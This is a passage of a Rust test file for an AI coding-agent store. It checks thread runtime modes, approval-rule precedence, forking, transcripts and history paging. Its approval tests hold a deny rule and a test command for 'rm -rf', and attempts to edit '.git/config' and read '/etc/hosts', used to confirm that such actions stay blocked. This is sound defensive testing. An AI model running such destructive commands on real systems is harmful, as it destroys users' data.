    let second = ok_or_panic(
        store.ensure_scratch_project(&scratch_root).await,
        "ensure_scratch_project second",
    );
    assert_eq!(second, first);

    let projects = ok_or_panic(store.list_projects().await, "list_projects");
    assert_eq!(projects.len(), 1);

    db.close().await;
}

#[tokio::test]
async fn thread_runtime_mode_persists_through_create_set_and_reads() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());
    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: Some("RuntimeModeRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );

    let default_thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("Default mode".to_string()),
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create default thread",
    );
    assert_eq!(default_thread.runtime_mode, RuntimeMode::ApprovalRequired);

    let full_thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("Full mode".to_string()),
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: Some(RuntimeMode::FullAccess),
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create full thread",
    );
    assert_eq!(full_thread.runtime_mode, RuntimeMode::FullAccess);

    let mut global_rx = store.subscribe_global_threads();
    let updated = ok_or_panic(
        store
            .set_thread_runtime_mode(&default_thread.id, RuntimeMode::AutoAcceptEdits)
            .await,
        "set_thread_runtime_mode",
    );
    assert_eq!(updated.runtime_mode, RuntimeMode::AutoAcceptEdits);

    let fetched = ok_or_panic(store.get_thread(&default_thread.id).await, "get_thread");
    assert_eq!(fetched.runtime_mode, RuntimeMode::AutoAcceptEdits);

    let listed = ok_or_panic(
        store.list_threads(Some(&project.id), false).await,
        "list_threads",
    );
    let listed_default = listed.iter().find(|t| t.id == default_thread.id);
    assert_eq!(
        listed_default.map(|t| t.runtime_mode),
        Some(RuntimeMode::AutoAcceptEdits)
    );

    let mut saw_update = false;
    while let Ok(item) = global_rx.try_recv() {
        if let DurableEvent::ThreadUpdated { thread } = item.event
            && thread.id == default_thread.id
        {
            assert_eq!(thread.runtime_mode, RuntimeMode::AutoAcceptEdits);
            saw_update = true;
        }
    }
    assert!(saw_update, "expected ThreadUpdated event on global bus");

    db.close().await;
}

#[tokio::test]
async fn thread_interaction_mode_persists_through_create_set_and_reads() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());
    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: Some("InteractionModeRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );

    let default_thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("Default mode".to_string()),
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create default thread",
    );
    assert_eq!(default_thread.interaction_mode, InteractionMode::Default);

    let plan_thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("Plan mode".to_string()),
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: Some(InteractionMode::Plan),
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create plan thread",
    );
    assert_eq!(plan_thread.interaction_mode, InteractionMode::Plan);

    let mut global_rx = store.subscribe_global_threads();
    let updated = ok_or_panic(
        store
            .set_thread_interaction_mode(&default_thread.id, InteractionMode::Plan)
            .await,
        "set_thread_interaction_mode",
    );
    assert_eq!(updated.interaction_mode, InteractionMode::Plan);

    let fetched = ok_or_panic(store.get_thread(&default_thread.id).await, "get_thread");
    assert_eq!(fetched.interaction_mode, InteractionMode::Plan);

    let listed = ok_or_panic(
        store.list_threads(Some(&project.id), false).await,
        "list_threads",
    );
    let listed_default = listed.iter().find(|t| t.id == default_thread.id);
    assert_eq!(
        listed_default.map(|t| t.interaction_mode),
        Some(InteractionMode::Plan)
    );

    let mut saw_update = false;
    while let Ok(item) = global_rx.try_recv() {
        if let DurableEvent::ThreadUpdated { thread } = item.event
            && thread.id == default_thread.id
        {
            assert_eq!(thread.interaction_mode, InteractionMode::Plan);
            saw_update = true;
        }
    }
    assert!(saw_update, "expected ThreadUpdated event on global bus");

    db.close().await;
}

#[tokio::test]
async fn evaluate_approval_rules_enforces_runtime_mode_precedence() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let main_repo = ok_or_panic(tempfile::tempdir(), "main repo tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let outside_dir = ok_or_panic(tempfile::tempdir(), "outside tempdir");
    let root = proj_dir.path();
    let linked_gitdir = main_repo.path().join(".git/worktrees/wt");
    ok_or_panic(std::fs::create_dir_all(&linked_gitdir), "mkdir gitdir");
    ok_or_panic(
        std::fs::write(
            root.join(".git"),
            format!("gitdir: {}\n", linked_gitdir.display()),
        ),
        "write .git file",
    );
    ok_or_panic(std::fs::create_dir_all(root.join("src")), "mkdir src");
    ok_or_panic(std::fs::write(root.join("src/lib.rs"), ""), "write lib.rs");

    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());
    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: root.to_string_lossy().into_owned(),
                name: Some("PrecedenceRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("Precedence".to_string()),
                    provider: None,
                    provider_agent_id: Some("opencode".to_string()),
                    model: None,
                    workspace_mode: None,
                    runtime_mode: Some(RuntimeMode::ApprovalRequired),
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );

    // Explicit rules: deny `rm -rf` and deny editing `src/secret.rs`, allow `cargo test`.
    for (tool_kind, pattern, decision) in [
        ("execute", "rm -rf", ApprovalRuleDecision::Deny),
        ("edit", "src/secret.rs", ApprovalRuleDecision::Deny),
        ("execute", "cargo test", ApprovalRuleDecision::Allow),
    ] {
        ok_or_panic(
            store
                .upsert_approval_rule(&ApprovalRulesUpsertParams {
                    project_id: Some(project.id.clone()),
                    provider_agent_id: "opencode".to_string(),
                    tool_kind: tool_kind.to_string(),
                    pattern: pattern.to_string(),
                    decision,
                })
                .await,
            "upsert rule",
        );
    }

    let compound_cmd = permission_subject(
        &serde_json::json!({ "toolCall": { "kind": "execute", "rawInput": { "command": "echo hi && uname" } } }),
        root,
    );
    let plain_allowed_cmd = permission_subject(
        &serde_json::json!({ "toolCall": { "kind": "execute", "rawInput": { "command": "cargo test --all" } } }),
        root,
    );
    let plain_other_cmd = permission_subject(
        &serde_json::json!({ "toolCall": { "kind": "execute", "rawInput": { "command": "ls -la" } } }),
        root,
    );
    let denied_cmd = permission_subject(
        &serde_json::json!({ "toolCall": { "kind": "execute", "rawInput": { "command": "rm -rf /tmp/x" } } }),
        root,
    );
    let workspace_edit = permission_subject(
        &serde_json::json!({ "toolCall": { "kind": "edit", "rawInput": { "file_path": "src/lib.rs" } } }),
        root,
    );
    let workspace_move = permission_subject(
        &serde_json::json!({ "toolCall": { "kind": "move", "locations": [{ "path": "src/lib.rs" }, { "path": "src/new.rs" }] } }),
        root,
    );
    let denied_edit = permission_subject(
        &serde_json::json!({ "toolCall": { "kind": "edit", "rawInput": { "file_path": "src/secret.rs" } } }),
        root,
    );
    let outside_edit = permission_subject(
        &serde_json::json!({
            "toolCall": {
                "kind": "edit",
                "rawInput": { "file_path": outside_dir.path().join("ext.txt").to_string_lossy() }
            }
        }),
        root,
    );
    let git_edit = permission_subject(
        &serde_json::json!({ "toolCall": { "kind": "edit", "rawInput": { "file_path": ".git/config" } } }),
        root,
    );
    let linked_git_edit = permission_subject(
        &serde_json::json!({
            "toolCall": {
                "kind": "edit",
                "rawInput": { "file_path": linked_gitdir.join("config").to_string_lossy() }
            }
        }),
        root,
    );
    let read_outside = permission_subject(
        &serde_json::json!({ "toolCall": { "kind": "read", "rawInput": { "file_path": "/etc/hosts" } } }),
        root,
    );

    // 1. approval-required: unchanged behavior.
    assert_eq!(
        ok_or_panic(
            store
                .evaluate_approval_rules(&thread.id, &plain_allowed_cmd)
                .await,
            "eval"
        ),
        RuleVerdict::Allow
    );
    assert_eq!(
        ok_or_panic(
            store
                .evaluate_approval_rules(&thread.id, &workspace_edit)
                .await,
            "eval"
        ),
        RuleVerdict::Ask
    );
    assert_eq!(
        ok_or_panic(
            store
                .evaluate_approval_rules(&thread.id, &compound_cmd)
                .await,
            "eval"
        ),
        RuleVerdict::Ask
    );

    // 2. auto-accept-edits: allows read/search/think and in-workspace edit/delete/move;
    //    asks for execute (unless rule) and outside-workspace edit; deny and .git still hold.
    ok_or_panic(
        store
            .set_thread_runtime_mode(&thread.id, RuntimeMode::AutoAcceptEdits)
            .await,
        "set auto-accept-edits",
    );
    assert_eq!(
        ok_or_panic(
            store
                .evaluate_approval_rules(&thread.id, &workspace_edit)
                .await,
            "eval"
        ),
        RuleVerdict::Allow
    );
    assert_eq!(
        ok_or_panic(
            store
                .evaluate_approval_rules(&thread.id, &workspace_move)
                .await,
            "eval"
        ),
        RuleVerdict::Allow
    );
    assert_eq!(
        ok_or_panic(
            store
                .evaluate_approval_rules(&thread.id, &read_outside)
                .await,
            "eval"
        ),
        RuleVerdict::Allow
    );
    assert_eq!(
        ok_or_panic(
            store
                .evaluate_approval_rules(&thread.id, &plain_other_cmd)
                .await,
            "eval"
        ),
        RuleVerdict::Ask
    );
    assert_eq!(
        ok_or_panic(
            store
                .evaluate_approval_rules(&thread.id, &outside_edit)
                .await,
            "eval"
        ),
        RuleVerdict::Ask
    );
    assert_eq!(
        ok_or_panic(
            store
                .evaluate_approval_rules(&thread.id, &denied_edit)
                .await,
            "eval"
        ),
        RuleVerdict::Deny
    );
    assert_eq!(
        ok_or_panic(
            store.evaluate_approval_rules(&thread.id, &git_edit).await,
            "eval"
        ),
        RuleVerdict::Ask
    );

    // 3. auto and full-access: allow compound commands and outside paths,
    //    while explicit deny still denies and .git / linked gitdir still ask.
    for mode in [RuntimeMode::Auto, RuntimeMode::FullAccess] {
        ok_or_panic(
            store.set_thread_runtime_mode(&thread.id, mode).await,
            "set mode",
        );
        assert_eq!(
            ok_or_panic(
                store
                    .evaluate_approval_rules(&thread.id, &compound_cmd)
                    .await,
                "eval compound"
            ),
            RuleVerdict::Allow,
            "{mode:?}"
        );
        assert_eq!(
            ok_or_panic(
                store
                    .evaluate_approval_rules(&thread.id, &outside_edit)
                    .await,
                "eval outside"
            ),
            RuleVerdict::Allow,
            "{mode:?}"
        );
        assert_eq!(
            ok_or_panic(
                store.evaluate_approval_rules(&thread.id, &denied_cmd).await,
                "eval denied cmd"
            ),
            RuleVerdict::Deny,
            "{mode:?}"
        );
        assert_eq!(
            ok_or_panic(
                store
                    .evaluate_approval_rules(&thread.id, &denied_edit)
                    .await,
                "eval denied edit"
            ),
            RuleVerdict::Deny,
            "{mode:?}"
        );
        assert_eq!(
            ok_or_panic(
                store.evaluate_approval_rules(&thread.id, &git_edit).await,
                "eval git"
            ),
            RuleVerdict::Ask,
            "{mode:?}"
        );
        assert_eq!(
            ok_or_panic(
                store
                    .evaluate_approval_rules(&thread.id, &linked_git_edit)
                    .await,
                "eval linked git"
            ),
            RuleVerdict::Ask,
            "{mode:?}"
        );
    }

    db.close().await;
}

#[tokio::test]
async fn fork_thread_copies_history_through_a_turn_with_its_blobs() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());
    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: None,
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let source = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("Original".to_string()),
                    provider: None,
                    provider_agent_id: None,
                    model: Some("opus".to_string()),
                    workspace_mode: None,
                    runtime_mode: Some(RuntimeMode::FullAccess),
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );

    // Two finished turns; the first one has a tool output large enough to spill to a blob.
    let mut turn_ids = Vec::new();
    for (index, prompt) in ["first question", "second question"].iter().enumerate() {
        let turn = ok_or_panic(store.create_turn(&source.id).await, "create_turn");
        let events = vec![
            DurableEvent::UserMessage {
                thread_id: source.id.clone(),
                turn_id: turn.id.clone(),
                message_id: format!("user-{index}"),
                text: (*prompt).to_string(),
                attachments: Vec::new(),
                context_json: None,
            },
            DurableEvent::ToolCallFinished {
                thread_id: source.id.clone(),
                turn_id: turn.id.clone(),
                call_id: format!("call-{index}"),
                status: "completed".to_string(),
                output: Some("x".repeat(70 * 1024)),
                raw_output: None,
                images: Vec::new(),
            },
            DurableEvent::MessageCompleted {
                thread_id: source.id.clone(),
                turn_id: turn.id.clone(),
                message_id: format!("assistant-{index}"),
                content_index: 0,
                text: format!("answer {index}"),
            },
            DurableEvent::PermissionRequested {
                thread_id: source.id.clone(),
                turn_id: Some(turn.id.clone()),
                approval_id: format!("approval-{index}"),
                tool_name: "execute".to_string(),
                summary: "run".to_string(),
                payload: serde_json::json!({}),
                rule_candidate: None,
                auto_resolved: None,
            },
        ];
        for event in events {
            ok_or_panic(
                store
                    .append_durable_event(&source.id, Some(&turn.id), event)
                    .await,
                "append",
            );
        }
        ok_or_panic(
            store
                .finish_turn(&turn.id, TurnStatus::Completed, None, None, None)
                .await,
            "finish_turn",
        );
        turn_ids.push(turn.id);
    }
    let Some(first_turn_id) = turn_ids.first().cloned() else {
        panic!("expected a first turn");
    };

    let forked = ok_or_panic(
        store
            .fork_thread(kingscode_core::ForkThreadRequest {
                source_thread_id: source.id.clone(),
                target_thread_id: Some("fork-1".to_string()),
                up_to_turn_id: Some(first_turn_id.clone()),
                up_to_turn_index: None,
                title: None,
                side_chat: true,
            })
            .await,
        "fork_thread",
    );
    assert_eq!(forked.thread.id, "fork-1");
    assert!(forked.thread.side_chat);
    assert_eq!(forked.thread.title, "Original (fork)");
    assert_eq!(forked.thread.model.as_deref(), Some("opus"));
    assert_eq!(forked.thread.runtime_mode, RuntimeMode::FullAccess);
    assert_eq!(
        forked.thread.forked_from_thread_id.as_deref(),
        Some(source.id.as_str())
    );
    assert_eq!(
        forked.thread.forked_from_turn_id.as_deref(),
        Some(first_turn_id.as_str())
    );
    assert!(!forked.is_at_latest_turn);
    assert_eq!(
        forked.transcript,
        "User: first question\n\nAssistant: answer 0"
    );

    let fork_turns = ok_or_panic(store.list_turns("fork-1").await, "fork turns");
    assert_eq!(fork_turns.len(), 1);
    let fork_sub = ok_or_panic(store.subscribe_thread("fork-1", 0).await, "subscribe fork");
    let kinds: Vec<&str> = fork_sub
        .initial
        .events
        .iter()
        .map(|record| match &record.event {
            DurableEvent::UserMessage { .. } => "user",
            DurableEvent::ToolCallFinished { .. } => "tool",
            DurableEvent::MessageCompleted { .. } => "assistant",
            _ => "other",
        })
        .collect();
    // The approval stays with the source; the second turn is not copied.
    assert_eq!(kinds, vec!["user", "tool", "assistant"]);
    for record in &fork_sub.initial.events {
        assert_eq!(record.thread_id, "fork-1");
    }

    // The fork reads the full spilled output from its own blob, even after the source is gone.
    ok_or_panic(store.delete_thread(&source.id).await, "delete source");
    let output = ok_or_panic(
        store.read_tool_output("fork-1", "call-0").await,
        "read output",
    );
    assert_eq!(output.output.map(|text| text.len()), Some(70 * 1024));

    db.close().await;
}

#[tokio::test]
async fn conversation_transcript_lists_user_and_assistant_messages_in_order() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());
    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: None,
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: None,
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );
    assert_eq!(
        ok_or_panic(store.conversation_transcript(&thread.id).await, "empty"),
        ""
    );
    let turn = ok_or_panic(store.create_turn(&thread.id).await, "create_turn");
    for event in [
        DurableEvent::UserMessage {
            thread_id: thread.id.clone(),
            turn_id: turn.id.clone(),
            message_id: "u1".to_string(),
            text: "Add a login page".to_string(),
            attachments: Vec::new(),
            context_json: None,
        },
        DurableEvent::ThinkingCompleted {
            thread_id: thread.id.clone(),
            turn_id: turn.id.clone(),
            message_id: "a1".to_string(),
            content_index: 0,
            text: "private reasoning".to_string(),
        },
        DurableEvent::MessageCompleted {
            thread_id: thread.id.clone(),
            turn_id: turn.id.clone(),
            message_id: "a1".to_string(),
            content_index: 1,
            text: "Added it.".to_string(),
        },
    ] {
        ok_or_panic(
            store
                .append_durable_event(&thread.id, Some(&turn.id), event)
                .await,
            "append",
        );
    }
    assert_eq!(
        ok_or_panic(
            store.conversation_transcript(&thread.id).await,
            "transcript"
        ),
        "User: Add a login page\n\nAssistant: Added it."
    );
    db.close().await;
}

#[tokio::test]
async fn update_thread_workspace_persists_branch_and_worktree() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db);
    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: Some("WorkspaceRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: None,
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );

    let moved = ok_or_panic(
        store
            .update_thread_workspace(
                &thread.id,
                Some(Some("feature/x".to_string())),
                Some(Some("/tmp/wt-x".to_string())),
            )
            .await,
        "move to worktree",
    );
    assert_eq!(moved.branch.as_deref(), Some("feature/x"));
    assert_eq!(moved.worktree_path.as_deref(), Some("/tmp/wt-x"));
    assert_eq!(
        moved.workspace_mode,
        kingscode_protocol::WorkspaceMode::Worktree
    );

    // Absent fields stay; the branch alone can change.
    let rebranched = ok_or_panic(
        store
            .update_thread_workspace(&thread.id, Some(Some("feature/y".to_string())), None)
            .await,
        "rebranch",
    );
    assert_eq!(rebranched.branch.as_deref(), Some("feature/y"));
    assert_eq!(rebranched.worktree_path.as_deref(), Some("/tmp/wt-x"));

    // Clearing the worktree returns the thread to the project folder.
    let local = ok_or_panic(
        store
            .update_thread_workspace(&thread.id, None, Some(None))
            .await,
        "back to local",
    );
    assert_eq!(local.worktree_path, None);
    assert_eq!(
        local.workspace_mode,
        kingscode_protocol::WorkspaceMode::Local
    );
    let reread = ok_or_panic(store.get_thread(&thread.id).await, "get_thread");
    assert_eq!(reread.branch.as_deref(), Some("feature/y"));
}

#[tokio::test]
async fn windowed_subscribe_replays_newest_turns_and_pages_older_ones() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let (store, project) = store_with_project(&data_dir, &proj_dir).await;
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("Paged".to_string()),
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "opencode",
            )
            .await,
        "create_thread",
    );

    // Five turns, each with one user message; the first also records thread state (a mode).
    let mut turns = Vec::new();
    for index in 0..5 {
        let turn = ok_or_panic(store.create_turn(&thread.id).await, "create_turn");
        ok_or_panic(
            store
                .append_durable_event(
                    &thread.id,
                    Some(&turn.id),
                    DurableEvent::UserMessage {
                        thread_id: thread.id.clone(),
                        turn_id: turn.id.clone(),
                        message_id: format!("message-{index}"),
                        text: format!("turn {index}"),
                        attachments: Vec::new(),
                        context_json: None,
                    },
                )
                .await,
            "append user message",
        );
        if index == 0 {
            ok_or_panic(
                store
                    .append_durable_event(
                        &thread.id,
                        Some(&turn.id),
                        DurableEvent::ModeChanged {
                            thread_id: thread.id.clone(),
                            mode_id: "plan".to_string(),
                        },
                    )
                    .await,
                "append mode change",
            );
        }
        turns.push(turn);
    }
    let message_ids = |events: &[ThreadEventRecord]| -> Vec<String> {
        events
            .iter()
            .filter_map(|record| match &record.event {
                DurableEvent::UserMessage { message_id, .. } => Some(message_id.clone()),
                _ => None,
            })
            .collect()
    };
    let has_mode_change = |events: &[ThreadEventRecord]| {
        events
            .iter()
            .any(|record| matches!(record.event, DurableEvent::ModeChanged { .. }))
    };
    let turn_index = |position: usize| match turns.get(position) {
        Some(turn) => turn.turn_index,
        None => panic!("missing turn {position}"),
    };

    // A full replay is unchanged.
    let full = ok_or_panic(
        store.subscribe_thread(&thread.id, 0).await,
        "full subscribe",
    );
    assert_eq!(message_ids(&full.initial.events).len(), 5);
    assert_eq!(full.initial.history_start_turn_index, None);

    // The newest two turns, plus thread state recorded under the first turn.
    let windowed = ok_or_panic(
        store.subscribe_thread_window(&thread.id, 0, Some(2)).await,
        "windowed subscribe",
    );
    assert_eq!(
        message_ids(&windowed.initial.events),
        ["message-3", "message-4"]
    );
    assert!(has_mode_change(&windowed.initial.events));
    assert_eq!(
        windowed.initial.history_start_turn_index,
        Some(turn_index(3))
    );
    assert_eq!(
        windowed.initial.last_replayed_seq,
        full.initial.last_replayed_seq
    );

    // Pages walk back to the first turn, then report the thread complete.
    let page = ok_or_panic(
        store
            .read_thread_history_page(&thread.id, turn_index(3), Some(2))
            .await,
        "first page",
    );
    assert_eq!(message_ids(&page.events), ["message-1", "message-2"]);
    assert!(!has_mode_change(&page.events));
    assert_eq!(page.history_start_turn_index, Some(turn_index(1)));
    let last = ok_or_panic(
        store
            .read_thread_history_page(&thread.id, turn_index(1), Some(2))
            .await,
        "last page",
    );
    assert_eq!(message_ids(&last.events), ["message-0"]);
    assert_eq!(last.history_start_turn_index, None);

    // A resumed subscribe replays only newer events, never a window.
    let resumed = ok_or_panic(
        store
            .subscribe_thread_window(&thread.id, full.initial.last_replayed_seq, Some(2))
            .await,
        "resumed subscribe",
    );
    assert!(resumed.initial.events.is_empty());
    assert_eq!(resumed.initial.history_start_turn_index, None);

    // Rolled-back turns are kept in the window but not counted toward its size.
    ok_or_panic(
        store.supersede_turns_after(&thread.id, turn_index(2)).await,
        "supersede",
    );
    let after_rollback = ok_or_panic(
        store.subscribe_thread_window(&thread.id, 0, Some(2)).await,
        "subscribe after rollback",
    );
    assert_eq!(
        message_ids(&after_rollback.initial.events),
        ["message-1", "message-2", "message-3", "message-4"]
    );
    assert_eq!(
        after_rollback.initial.history_start_turn_index,
        Some(turn_index(1))
    );
}

#[tokio::test]
async fn project_env_vars_persist_sanitize_and_clear() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "data_dir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj_dir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db);

    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: Some("EnvRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );
    assert!(project.env_vars.is_empty());

    let mut vars = std::collections::BTreeMap::new();
    vars.insert("APP_ENV".to_string(), "staging".to_string());
    vars.insert("  LOG_LEVEL  ".to_string(), "debug".to_string());
    vars.insert("".to_string(), "dropped".to_string());
    vars.insert("BAD=KEY".to_string(), "dropped".to_string());

    let updated = ok_or_panic(
        store
            .update_project(kingscode_protocol::ProjectUpdateParams {
                project_id: project.id.clone(),
                env_vars: Some(vars),
                ..kingscode_protocol::ProjectUpdateParams::default()
            })
            .await,
        "update_project env_vars",
    );
    assert_eq!(updated.env_vars.len(), 2);
    assert_eq!(
        updated.env_vars.get("APP_ENV").map(String::as_str),
        Some("staging")
    );
    assert_eq!(
        updated.env_vars.get("LOG_LEVEL").map(String::as_str),
        Some("debug")
    );

    // Reload from SQLite to confirm persistence.
    let reloaded = ok_or_panic(store.get_project(&project.id).await, "get_project");
    assert_eq!(reloaded.env_vars, updated.env_vars);

    // Updating another field preserves env_vars.
    let renamed = ok_or_panic(
        store
            .update_project(kingscode_protocol::ProjectUpdateParams {
                project_id: project.id.clone(),
                name: Some("EnvRepoRenamed".to_string()),
                ..kingscode_protocol::ProjectUpdateParams::default()
            })
            .await,
        "rename project",
    );
    assert_eq!(renamed.env_vars, updated.env_vars);

    // Clearing via empty map removes stored vars.
    let cleared = ok_or_panic(
        store
            .update_project(kingscode_protocol::ProjectUpdateParams {
                project_id: project.id.clone(),
                env_vars: Some(std::collections::BTreeMap::new()),
                ..kingscode_protocol::ProjectUpdateParams::default()
            })
            .await,
        "clear env_vars",
    );
    assert!(cleared.env_vars.is_empty());
}

#[tokio::test]
async fn reconcile_closes_open_tool_calls_and_is_idempotent() {
    let data_dir = ok_or_panic(tempfile::tempdir(), "tempdir");
    let proj_dir = ok_or_panic(tempfile::tempdir(), "proj tempdir");
    let db = ok_or_panic(CoreDb::open(data_dir.path()).await, "CoreDb::open");
    let store = CoreStore::new(db.clone());

    let project = ok_or_panic(
        store
            .add_project(ProjectAddParams {
                id: None,
                root_path: proj_dir.path().to_string_lossy().into_owned(),
                name: Some("ReconcileToolsRepo".to_string()),
                setup_script: None,
            })
            .await,
        "add_project",
    );
    let thread = ok_or_panic(
        store
            .create_thread(
                ThreadCreateParams {
                    id: None,
                    project_id: project.id.clone(),
                    title: Some("Stale background tool call".to_string()),
                    provider: None,
                    provider_agent_id: None,
                    model: None,
                    workspace_mode: None,
                    runtime_mode: None,
                    interaction_mode: None,
                    branch: None,
                    base_ref: None,
                    worktree_path: None,
                    start_from_origin: None,
                    initial_message: None,
                    worktree_submodules: None,
                },
                "codex",
            )
            .await,
        "create_thread",
    );

    let turn = ok_or_panic(store.create_turn(&thread.id).await, "create turn 1");
    ok_or_panic(
        store
            .finish_turn(&turn.id, TurnStatus::Completed, None, None, None)
            .await,
        "finish turn 1",
    );

    // 1. Already finished via ToolCallFinished -> untouched.
    ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::ToolCallStarted {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    call_id: "call_finished".to_string(),
                    title: "Done cmd".to_string(),
                    tool_kind: "execute".to_string(),
                    raw_input: serde_json::json!({"command": "echo ok"}),
                    parent_call_id: None,
                },
            )
            .await,
        "start finished call",
    );
    ok_or_panic(
        store
            .append_durable_event(
                &thread.id,
                Some(&turn.id),
                DurableEvent::ToolCallFinished {
                    thread_id: thread.id.clone(),
                    turn_id: turn.id.clone(),
                    call_id: "call_finished".to_string(),
                    status: "completed".to_string(),
                    output: Some("ok".to_string()),
                    raw_output: None,
                    images: Vec::new(),
                },
            )
            .await,
        "finish call",
    );

    // 2. Already finished via terminal ToolCallUpdated -> untouched.
    ok_or_panic(
        store
            .append_durable_event(
